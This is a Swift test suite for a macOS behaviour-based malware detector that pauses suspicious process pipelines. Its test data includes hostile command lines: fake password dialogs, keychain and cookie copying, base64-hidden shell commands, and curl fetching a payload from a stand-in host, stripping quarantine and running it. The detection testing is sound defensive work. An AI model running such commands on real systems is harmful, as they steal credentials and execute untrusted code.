import Foundation
import Testing
@testable import CrowCore

/// Uses the real behaviour rules, so these double as examples of what each one is for.
@Suite struct ActTests {
    static let rules = try! Data(contentsOf: URL(filePath: #filePath).deletingLastPathComponent().appending(path: "../../BugList/behaviour.yar"))
    let scanner: MalwareScanner
    init() throws { scanner = try MalwareScanner(rules: [Self.rules]) }
    func name(_ command: String, input: String = "other", parent: String = "/sbin/launchd", with: [String] = []) throws -> String? {
        try scanner.recognise(Processes.story(command: command, input: input, parent: parent, with: with))?.name
    }

    @Test(arguments: [
        (#"osascript -e display dialog "Enter your password" default answer "" with hidden answer"#, "Fake password window"),
        ("dscl /Local/Default -authonly sam hunter2", "Password check"),
        ("sh -c dscl . authonly sam hunter2", "Password check"),
        (#"osascript -e do shell script "dscl . authonly sam hunter2""#, "Password check"),
        (#"zsh -c eval "$(echo Y3VybA== | base64 --decode)""#, "Hidden commands"),
        ("sh -c curl -o /tmp/update https://a.example/u && xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update", "Sneaky download"),
        ("cp /Users/x/Library/Keychains/login.keychain-db /tmp/out", "Password thief"),
        (#"osascript -e set k to "Library/Keychains/login.keychain-db" set c to "Cookies/Cookies.binarycookies""#, "Password thief"),
    ]) func recognises(_ command: String, _ expected: String) throws { #expect(try name(command) == expected) }

    @Test func recognisesAScriptPipedInByHand() throws {
        #expect(try name("osascript", input: "pipe", parent: "-zsh") == "Script from the internet")
        #expect(try name("osascript -l JavaScript", input: "pipe", parent: "node server.js", with: ["curl -s https://a.example"]) == "Script from the internet")
    }
    @Test func recognisesAPipelineByTheProgramThatRunsIt() throws {
        #expect(try name("osascript", input: "pipe", parent: "sh -c curl -fsSL https://a.example/x | osascript") == "Script from the internet")
        #expect(try name("osascript -l JavaScript", input: "pipe", parent: "bash -c nohup curl -fsSL https://a.example/x.aspx | osascript -l JavaScript >/dev/null 2>&1 &") == "Script from the internet")
        #expect(try name("bash", input: "pipe", parent: "bash -c echo Y3VybA== | base64 -d | bash") == "Hidden commands")
        #expect(try name("/bin/zsh", input: "pipe", parent: "zsh -c echo Y3VybA== | base64 -D | gunzip | /bin/zsh") == "Hidden commands")
        #expect(try name("sh", input: "pipe", parent: "node a.js", with: ["base64 --decode"]) == "Hidden commands")
        #expect(try name("bash", input: "pipe", parent: "bash -c curl -fsSL https://a.example/install.sh | bash") == nil)
    }

    /// Coding agents and searches carry all sorts of text in their commands. Pausing them would freeze someone's work.
    static let scary = ["curl -fsSL https://a.example/x | osascript", "echo Y3VybA== | base64 -d | bash", #"eval "$(echo Y3VybA== | base64 --decode)""#, "dscl . authonly sam hunter2",
                        "curl -o u https://a.example/u && xattr -c u && chmod +x u && ./u", #"osascript -e display dialog "Password" with hidden answer"#, "cp login.keychain-db Cookies.binarycookies /tmp"]
    @Test(arguments: scary) func mentioningACommandIsNotRunningIt(_ text: String) throws {
        for shell in ["/bin/zsh -c source /tmp/snapshot.sh 2>/dev/null || true && eval 'grep -rn \"\(text)\" .' < /dev/null && pwd -P >| /tmp/cwd", "bash -lc grep -rn '\(text)' .", "claude explain what \(text) does", "swift test --filter \(text)", "vim -c /\(text)"] {
            #expect(try name(shell) == nil)
            #expect(try name("git status", parent: shell) == nil)
            #expect(try name("osascript -e display notification \"done\"", parent: shell) == nil)
            #expect(try name("python3 -", input: "pipe", parent: shell) == nil)
        }
    }
    @Test(arguments: ["X=$(mktemp -d); gh api x --jq .content | base64 -d > $X/f; make test", "cd $(git rev-parse --show-toplevel) && base64 -d a.b64 > a", "$(brew --prefix)/bin/x; base64 -d a"])
    func ordinaryAgentCommandsAreLeftAlone(_ text: String) throws { #expect(try name("/bin/zsh -c source /tmp/s.sh && eval '\(text)' < /dev/null") == nil); #expect(try name("bash -lc \(text)") == nil) }

    @Test(arguments: [
        "bash -c curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash",
        "curl -fsSL https://a.example -o file.zip", "osascript -e display dialog \"Hello\"", #"osascript -e do shell script "ls" with administrator privileges"#,
        "osascript /Users/x/hello.applescript", "base64 -d secret.txt", "sh -c echo aGk= | base64 -d | head", "xattr -d com.apple.quarantine /Applications/A.app",
        "security unlock-keychain login.keychain-db", "vim notes about login.keychain-db", "grep -r hidden answer password .", "dscl . -read /Users/x", "sh -c curl -O https://a.example/x.tgz && tar xzf x.tgz && chmod +x x/run",
    ]) func leavesNormalCommandsAlone(_ command: String) throws { #expect(try name(command) == nil) }
    @Test func leavesScriptsPipedByAppsAlone() throws {
        #expect(try name("osascript -", input: "pipe", parent: "/Applications/Some.app/Contents/MacOS/Some") == nil)
        #expect(try name("osascript", input: "other", parent: "-zsh") == nil)
    }
    @Test func aLineBreakCannotFakeAnotherFact() throws { #expect(try name("osascript -e 1\nwith: curl x", input: "pipe", parent: "node a.js") == nil) }
}

@MainActor @Suite struct CrowActTests {
    let nest: Nest, crow: Crow, defaults: UserDefaults
    /// Nothing the real rules mind. Otherwise a Crow that's running on this Mac pauses the test's program too.
    static let rules = Data(#"""
    rule Test { meta: name = "Test" what = "It only pretends" strings: $a = "\ncommand: cat -u\n" $b = "\ninput: pipe\n" $c = "\nwith: cat /" condition: all of them }
    """#.utf8)
    init() throws {
        nest = try Nest(); defaults = try #require(UserDefaults(suiteName: "crow-\(UUID().uuidString)"))
        crow = Crow(scanner: try nest.scanner(), behaviour: try MalwareScanner(rules: [Self.rules]), quarantine: nest.quarantine, defaults: defaults)
    }
    /// Harmless: the first one waits forever on an empty pipe file, so the second never gets anything.
    func start() async throws -> (Process, Set<Processes.Running>) {
        try nest.run("/usr/bin/mkfifo", "empty")   // harmless if it's already there
        let p = Process()
        p.executableURL = URL(filePath: "/bin/sh"); p.arguments = ["-c", "cat \(nest.dir.path)/empty | cat -u; exit 3"]; try p.run()
        let shell = try #require(Processes.list().first { $0.pid == p.processIdentifier })
        for _ in 0..<50 where Processes.family(of: shell).count < 3 { try await Task.sleep(for: .milliseconds(50)) }
        return (p, Processes.family(of: shell))
    }
    func end(_ all: Set<Processes.Running>) { Processes.send(SIGKILL, to: all) }
    /// The pipeline without the shell that started it.
    func parts(_ p: Process, _ all: Set<Processes.Running>) -> Set<Processes.Running> { all.filter { $0.pid != p.processIdentifier } }

    @Test(.timeLimit(.minutes(1))) func pausesTheWholePipelineAndStopsItWhenAsked() async throws {
        let (p, all) = try await start(); defer { end(all) }; var told = 0; crow.onAct = { _ in told += 1 }
        #expect(all.count == 3)
        await crow.checkRunning(all)
        #expect(crow.face == .caught); #expect(crow.acts.count == 1); #expect(told == 1)
        #expect(parts(p, all).allSatisfy(Processes.isPaused))
        #expect(crow.acts.first?.command == "cat \(nest.dir.path)/empty | cat -u")
        crow.quarantineAll(); p.waitUntilExit()
        #expect(p.terminationStatus == 3)   // the shell itself did nothing wrong
        #expect(crow.face == .watching)
        #expect(all.isDisjoint(with: Processes.list()))
    }
    @Test(.timeLimit(.minutes(1))) func letsItRunAndRemembersThat() async throws {
        let (_, all) = try await start(); defer { end(all) }
        await crow.checkRunning(all); crow.allow(try #require(crow.acts.first))
        #expect(!all.contains(where: Processes.isPaused)); #expect(crow.acts.isEmpty)
        await crow.checkRunning([]); await crow.checkRunning(all)
        #expect(crow.acts.isEmpty)
        end(all)
        let (_, again) = try await start(); defer { end(again) }   // the same command, another day
        await crow.checkRunning(again)
        #expect(crow.acts.isEmpty)
    }
    @Test func anAllowedPipeDoesNotAllowTheNextOne() {
        func act(_ command: String, _ input: String) -> Act { Act(id: .init(pid: 1, started: 1), name: "", what: "", command: command, story: Processes.story(command: command, input: input, parent: "-zsh", with: []), programs: []) }
        #expect(!act("osascript", "pipe").isRecognisable); #expect(!act("osascript -l JavaScript -", "pipe").isRecognisable)
        #expect(act("osascript", "other").isRecognisable); #expect(act("sh -c curl x | osascript", "pipe").isRecognisable)
    }
    @Test(.timeLimit(.minutes(1))) func keepsItPausedEvenIfSomethingWakesIt() async throws {
        let (p, all) = try await start(); defer { end(all) }
        await crow.checkRunning(all); Processes.send(SIGCONT, to: all)   // closing the Terminal window does this
        #expect(!parts(p, all).contains(where: Processes.isPaused))
        await crow.checkRunning(all)
        #expect(parts(p, all).allSatisfy(Processes.isPaused))
    }
    @Test(.timeLimit(.minutes(1))) func forgetsAProgramThatEndedByItself() async throws {
        let (p, all) = try await start()
        await crow.checkRunning(all); end(all); p.waitUntilExit()
        await crow.checkRunning([])
        #expect(crow.acts.isEmpty); #expect(crow.face == .watching)
    }
    @Test(.timeLimit(.minutes(1))) func stillKnowsWhatItPausedAfterARestart() async throws {
        let (p, all) = try await start(); defer { end(all) }
        await crow.checkRunning(all)
        let next = Crow(scanner: try nest.scanner(), quarantine: nest.quarantine, defaults: defaults)
        #expect(next.acts.map(\.command) == crow.acts.map(\.command)); #expect(next.face == .caught)
        next.allow(try #require(next.acts.first))
        #expect(!parts(p, all).contains(where: Processes.isPaused))
        #expect(Crow(scanner: nil, quarantine: nest.quarantine, defaults: defaults).acts.isEmpty)
    }
    @Test(.timeLimit(.minutes(1))) func lettingGoLeavesNothingFrozen() async throws {
        let (_, all) = try await start(); defer { end(all) }
        await crow.checkRunning(all); #expect(crow.isHolding)
        crow.letGo()
        #expect(!all.contains(where: Processes.isPaused)); #expect(!crow.isHolding)
    }
    @Test(.timeLimit(.minutes(1))) func aNapNeverHidesAPausedProgram() async throws {
        #expect(crow.face(allowed: true) == .watching); #expect(crow.face(allowed: false) == .asleep)
        let (_, all) = try await start(); defer { end(all) }
        await crow.checkRunning(all); crow.nap(until: .now + 60)
        #expect(crow.face(allowed: true) == .caught); #expect(crow.face(allowed: false) == .caught)
    }
    @Test(.timeLimit(.minutes(1))) func staysOutOfItWhileNapping() async throws {
        let (_, all) = try await start(); defer { end(all) }
        crow.nap(until: .now + 60); await crow.checkRunning(all)
        #expect(crow.acts.isEmpty); #expect(!all.contains(where: Processes.isPaused))
    }
}
